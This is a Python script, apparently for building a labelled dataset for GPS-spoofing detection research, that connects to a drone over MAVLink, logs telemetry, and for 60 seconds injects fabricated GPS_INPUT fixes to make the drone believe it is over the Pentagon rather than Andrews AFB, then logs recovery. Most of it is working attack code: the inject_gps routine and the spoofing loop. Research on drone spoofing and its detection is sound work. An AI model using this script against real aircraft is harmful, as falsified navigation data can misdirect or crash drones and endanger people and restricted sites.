from pymavlink import mavutil
import time, csv, os, math
from datetime import datetime

CONNECTION   = 'udpin:0.0.0.0:14555'
LOG_FILE     = 'data/attack_flight.csv'
SPOOF_LAT    = 38.8719
SPOOF_LON    = -77.0563
SPOOF_ALT    = 50
NORMAL_SECS  = 30
ATTACK_SECS  = 60
NORMAL2_SECS = 30

HEADERS = ['timestamp','label','lat','lon','alt','relative_alt','vx','vy','vz',
    'roll','pitch','yaw','rollspeed','pitchspeed','yawspeed',
    'xacc','yacc','zacc','xgyro','ygyro','zgyro',
    'press_abs','press_diff','temperature','fix_type','satellites_visible',
    'eph','epv','battery_voltage','flight_mode','spoofed_lat','spoofed_lon','attack_active']

def get_tel(d, label, attack_active, spoofed_lat=None, spoofed_lon=None):
    row = {h: None for h in HEADERS}
    row['timestamp'] = datetime.utcnow().isoformat()
    row['label'] = label
    row['attack_active'] = int(attack_active)
    row['spoofed_lat'] = spoofed_lat
    row['spoofed_lon'] = spoofed_lon
    for mt in ['GLOBAL_POSITION_INT','ATTITUDE','RAW_IMU','SCALED_PRESSURE','GPS_RAW_INT','SYS_STATUS','HEARTBEAT']:
        m = d.recv_match(type=mt, blocking=True, timeout=0.3)
        if not m: continue
        if mt=='GLOBAL_POSITION_INT':
            row.update(lat=m.lat/1e7,lon=m.lon/1e7,alt=m.alt/1000,
                relative_alt=m.relative_alt/1000,vx=m.vx/100,vy=m.vy/100,vz=m.vz/100)
        elif mt=='ATTITUDE':
            row.update(roll=round(math.degrees(m.roll),3),pitch=round(math.degrees(m.pitch),3),
                yaw=round(math.degrees(m.yaw),3),rollspeed=round(m.rollspeed,4),
                pitchspeed=round(m.pitchspeed,4),yawspeed=round(m.yawspeed,4))
        elif mt=='RAW_IMU':
            row.update(xacc=m.xacc,yacc=m.yacc,zacc=m.zacc,
                xgyro=m.xgyro,ygyro=m.ygyro,zgyro=m.zgyro)
        elif mt=='SCALED_PRESSURE':
            row.update(press_abs=m.press_abs,press_diff=m.press_diff,temperature=m.temperature/100)
        elif mt=='GPS_RAW_INT':
            row.update(fix_type=m.fix_type,satellites_visible=m.satellites_visible,eph=m.eph,epv=m.epv)
        elif mt=='SYS_STATUS':
            row['battery_voltage'] = m.voltage_battery/1000
        elif mt=='HEARTBEAT':
            row['flight_mode'] = m.custom_mode
    return row

def inject_gps(d, lat, lon, alt):
    d.mav.gps_input_send(
        0, 0, 0,
        mavutil.mavlink.GPS_INPUT_IGNORE_FLAG_VEL_HORIZ |
        mavutil.mavlink.GPS_INPUT_IGNORE_FLAG_VEL_VERT |
        mavutil.mavlink.GPS_INPUT_IGNORE_FLAG_SPEED_ACCURACY,
        0, 0, 0,
        int(lat * 1e7), int(lon * 1e7), alt,
        1.0, 1.0, 0, 0, 0, 0, 10, 0)

def run_attack():
    print("""
╔══════════════════════════════════════════════╗
║     SKYWATCH — GPS SPOOFING ATTACK           ║
║     Phase 3 · Andrews AFB → Pentagon         ║
╚══════════════════════════════════════════════╝
    """)

    print("[SKYWATCH] Connecting to drone...")
    d = mavutil.mavlink_connection(CONNECTION)
    d.wait_heartbeat()
    print(f"[SKYWATCH] Connected — System {d.target_system}")

    os.makedirs('data', exist_ok=True)
    new_file = not os.path.exists(LOG_FILE) or os.path.getsize(LOG_FILE)==0
    f = open(LOG_FILE, 'a', newline='')
    w = csv.DictWriter(f, fieldnames=HEADERS)
    if new_file: w.writeheader()

    rows = 0
    try:
        # Phase 1 — Normal flight logging
        print(f"\n[SKYWATCH] Phase 1: Normal flight ({NORMAL_SECS}s)...")
        start = time.time()
        while time.time() - start < NORMAL_SECS:
            row = get_tel(d, 'normal_pre_attack', False)
            w.writerow(row); f.flush(); rows += 1
            elapsed = int(time.time() - start)
            print(f"[SKYWATCH] Normal flight... {elapsed}s | rows: {rows}", end='\r')
            time.sleep(0.4)

        # Phase 2 — GPS SPOOFING ATTACK
        print(f"\n\n[SKYWATCH] ⚠ ATTACK STARTED — Injecting fake GPS!")
        print(f"[SKYWATCH] Real location : Andrews AFB  (38.8117, -76.8644)")
        print(f"[SKYWATCH] Spoofed location: Pentagon   ({SPOOF_LAT}, {SPOOF_LON})")
        print(f"[SKYWATCH] Watch QGC — drone will jump on the map!\n")

        start = time.time()
        while time.time() - start < ATTACK_SECS:
            inject_gps(d, SPOOF_LAT, SPOOF_LON, SPOOF_ALT)
            row = get_tel(d, 'gps_spoof', True, SPOOF_LAT, SPOOF_LON)
            w.writerow(row); f.flush(); rows += 1
            elapsed = int(time.time() - start)
            print(f"[SKYWATCH] ⚠ SPOOFING ACTIVE {elapsed}s/{ATTACK_SECS}s | rows: {rows}", end='\r')
            time.sleep(0.4)

        # Phase 3 — Recovery
        print(f"\n\n[SKYWATCH] Attack ended — logging recovery phase ({NORMAL2_SECS}s)...")
        start = time.time()
        while time.time() - start < NORMAL2_SECS:
            row = get_tel(d, 'post_attack', False)
            w.writerow(row); f.flush(); rows += 1
            elapsed = int(time.time() - start)
            print(f"[SKYWATCH] Recovery... {elapsed}s | rows: {rows}", end='\r')
            time.sleep(0.4)

    except KeyboardInterrupt:
        print("\n\n[SKYWATCH] Attack interrupted")
    finally:
        f.close()
        print(f"""
╔══════════════════════════════════════════════╗
║  SKYWATCH — ATTACK COMPLETE                  ║
║  Rows logged : {rows}
║  Saved to    : {LOG_FILE}
╚══════════════════════════════════════════════╝
        """)

if __name__ == '__main__':
    run_attack()
